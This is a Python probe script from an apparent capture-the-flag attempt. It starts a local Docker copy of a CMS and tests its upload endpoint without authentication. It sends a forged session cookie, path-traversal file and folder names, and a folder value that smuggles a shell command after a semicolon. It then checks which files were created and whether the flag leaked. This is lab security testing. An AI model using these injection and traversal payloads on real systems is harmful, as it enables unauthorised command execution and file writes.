#!/usr/bin/env python3
from __future__ import annotations

import contextlib
import json
import os
import shutil
import socket
import sqlite3
import subprocess
import time
import urllib.error
import urllib.request
from pathlib import Path


CHAL = Path(__file__).resolve().parents[2]
ATTEMPT = Path(__file__).resolve().parent
OUT = ATTEMPT / "unauth_upload_side_effect_probe"
RUNTIME = OUT / "runtime"
SRC_RUNTIME = CHAL / "solve" / "attempt-codex-03" / "docker_runtime_samples" / "run-0"
IMAGE = os.environ.get("WHCMS_IMAGE", "whcms-codex03-init:latest")
NAME = "whcms-codex09-upload-side"


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


def docker_env() -> dict[str, str]:
    env = os.environ.copy()
    env.setdefault("DOCKER_HOST", f"unix://{Path.home()}/.colima/default/docker.sock")
    return env


def run(cmd: list[str], timeout: int = 60) -> subprocess.CompletedProcess[str]:
    return subprocess.run(cmd, text=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, env=docker_env(), timeout=timeout)


def rel(path: Path) -> str:
    return str(path.relative_to(CHAL))


def free_port() -> int:
    with contextlib.closing(socket.socket(socket.AF_INET, socket_STREAM := socket.SOCK_STREAM)) as sock:
        sock.bind(("127.0.0.1", 0))
        return int(sock.getsockname()[1])


def prepare() -> None:
    if OUT.exists():
        shutil.rmtree(OUT)
    for sub in ["data", "config", "logs", "uploads", "run"]:
        (RUNTIME / sub).mkdir(parents=True, exist_ok=True)
    for source_rel in [
        "data/whcms.sqlite",
        "config/uov_meta.json",
        "config/uov_public.bin",
        "logs/uov-selftest.log",
        "run/uov_private.json",
        "run/signer_secret",
    ]:
        dst = RUNTIME / source_rel
        dst.parent.mkdir(parents=True, exist_ok=True)
        shutil.copy2(SRC_RUNTIME / source_rel, dst)
    db = sqlite3.connect(RUNTIME / "data" / "whcms.sqlite")
    try:
        db.execute(
            "insert into posts(title, body, author, public, created_at) values(?,?,?,?,datetime('now'))",
            ("upload-side-control", "upload-side-body", "codex09", 1),
        )
        db.commit()
    finally:
        db.close()


def start_stack(port: int) -> subprocess.Popen:
    script = f"""
set -euo pipefail
printf '%s\\n' 'NHNC{{UPLOAD_SIDE_LOCAL_FLAG}}' >/flag.txt
chown root:root /flag.txt
chmod 0400 /flag.txt
export APP_ROOT=/app
export DATA_DIR=/app/data
export CONFIG_DIR=/app/config
export LOG_DIR=/app/logs
export UPLOAD_DIR=/app/uploads
export DB_PATH=/app/data/whcms.sqlite
export PUBLIC_KEY_PATH=/app/config/uov_public.bin
export PRIVATE_KEY_PATH=/run/whcms/uov_private.json
export SIGNER_SECRET_PATH=/run/whcms/signer_secret
export SIGNER_URL=http://127.0.0.1:9100
export HTTP_PORT=3000
export SIGNER_PORT=9100
export WS_SOCKET_PATH=/run/whcms/whws.sock
mkdir -p /app/data /app/config /app/logs /app/uploads /run/whcms
chown -R whcms:whcms /app/data /app/config /app/logs /app/uploads /run/whcms
gosu whcms /app/bin/whcms-signer >/work/{rel(OUT / 'signer.stdout')} 2>/work/{rel(OUT / 'signer.stderr')} &
gosu whcms /app/bin/whws >/work/{rel(OUT / 'whws.stdout')} 2>/work/{rel(OUT / 'whws.stderr')} &
gosu whcms /app/bin/whcms-web >/work/{rel(OUT / 'web.stdout')} 2>/work/{rel(OUT / 'web.stderr')} &
wait
"""
    cmd = [
        "docker",
        "run",
        "--rm",
        "--name",
        NAME,
        "-p",
        f"127.0.0.1:{port}:3000",
        "-v",
        f"{CHAL}:/work",
        "-v",
        f"{RUNTIME / 'data'}:/app/data",
        "-v",
        f"{RUNTIME / 'config'}:/app/config",
        "-v",
        f"{RUNTIME / 'logs'}:/app/logs",
        "-v",
        f"{RUNTIME / 'uploads'}:/app/uploads",
        "-v",
        f"{RUNTIME / 'run'}:/run/whcms",
        "--platform",
        "linux/amd64",
        "--entrypoint",
        "/bin/bash",
        IMAGE,
        "-lc",
        script,
    ]
    return subprocess.Popen(cmd, stdout=(OUT / "docker.stdout").open("wb"), stderr=(OUT / "docker.stderr").open("wb"), env=docker_env())


def wait_ready(proc: subprocess.Popen, port: int) -> None:
    deadline = time.time() + 70
    while time.time() < deadline:
        if proc.poll() is not None:
            raise RuntimeError(f"container exited before HTTP ready rc={proc.returncode}")
        try:
            with urllib.request.urlopen(f"http://127.0.0.1:{port}/", timeout=2) as resp:
                if resp.status == 200:
                    return
        except Exception:
            pass
        time.sleep(0.25)
    raise RuntimeError("web not ready")


def multipart(fields: dict[str, str], file_field: str, filename: str, content: bytes) -> tuple[bytes, str]:
    boundary = f"----codex09{int(time.time() * 1000)}"
    chunks = []
    for key, value in fields.items():
        chunks.append(f"--{boundary}\r\nContent-Disposition: form-data; name=\"{key}\"\r\n\r\n{value}\r\n".encode())
    chunks.append(
        f"--{boundary}\r\nContent-Disposition: form-data; name=\"{file_field}\"; filename=\"{filename}\"\r\n"
        "Content-Type: image/png\r\n\r\n".encode()
    )
    chunks.append(content)
    chunks.append(f"\r\n--{boundary}--\r\n".encode())
    return b"".join(chunks), f"multipart/form-data; boundary={boundary}"


def request(opener, port: int, path: str, fields: dict[str, str], filename: str, cookie: str | None = None) -> dict:
    tiny_png = bytes.fromhex(
        "89504e470d0a1a0a0000000d4948445200000001000000010802000000907753de"
        "0000000c4944415408d763f8ffff3f0005fe02fea73581e70000000049454e44ae426082"
    )
    body, ctype = multipart(fields, "file", filename, tiny_png)
    headers = {"Content-Type": ctype}
    if cookie:
        headers["Cookie"] = cookie
    req = urllib.request.Request(f"http://127.0.0.1:{port}{path}", data=body, headers=headers, method="POST")
    try:
        resp = opener.open(req, timeout=6)
    except urllib.error.HTTPError as err:
        resp = err
    raw = resp.read()
    return {
        "status": getattr(resp, "code", None),
        "headers": dict(resp.headers),
        "body_len": len(raw),
        "body_sample": raw[:300].decode("utf-8", "replace"),
    }


def tree(root: Path) -> list[str]:
    if not root.exists():
        return []
    rows = []
    for p in sorted(root.rglob("*")):
        rows.append(str(p.relative_to(root)) + ("/" if p.is_dir() else f":{p.stat().st_size}"))
    return rows


def main() -> int:
    prepare()
    port = free_port()
    proc = start_stack(port)
    opener = urllib.request.build_opener(NoRedirect)
    try:
        wait_ready(proc, port)
        before = tree(RUNTIME / "uploads")
        cases = [
            ("plain /upload", "/upload", {"folder": "unauth_plain"}, "plain.png", None),
            ("slash /upload/", "/upload/", {"folder": "unauth_slash"}, "slash.png", None),
            ("invalid sid", "/upload", {"folder": "unauth_cookie"}, "cookie.png", "sid=not-a-session"),
            ("metachar folder", "/upload", {"folder": "unauth;printf UPLOAD_SIDE>&4;.png"}, "meta.png", None),
            ("traversal folder", "/upload", {"folder": "../unauth_traverse"}, "trav.png", None),
            ("traversal filename", "/upload", {"folder": "unauth_file"}, "../travname.png", None),
        ]
        results = []
        for label, path, fields, filename, cookie in cases:
            results.append({"label": label, "response": request(opener, port, path, fields, filename, cookie)})
        after = tree(RUNTIME / "uploads")
        logs = {}
        for log in (RUNTIME / "logs").glob("*"):
            logs[log.name] = log.read_text(errors="replace")[-4000:]
        summary = {
            "port": port,
            "before_tree": before,
            "after_tree": after,
            "created_entries": [x for x in after if x not in before],
            "results": results,
            "flag_in_body": any("NHNC{" in r["response"].get("body_sample", "") for r in results),
            "logs": logs,
        }
        (OUT / "report.json").write_text(json.dumps(summary, indent=2) + "\n")
        (OUT / "summary.json").write_text(json.dumps(summary, indent=2) + "\n")
        print(json.dumps(summary, indent=2))
    finally:
        run(["docker", "rm", "-f", NAME], timeout=20)
        try:
            proc.wait(timeout=10)
        except subprocess.TimeoutExpired:
            proc.kill()
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
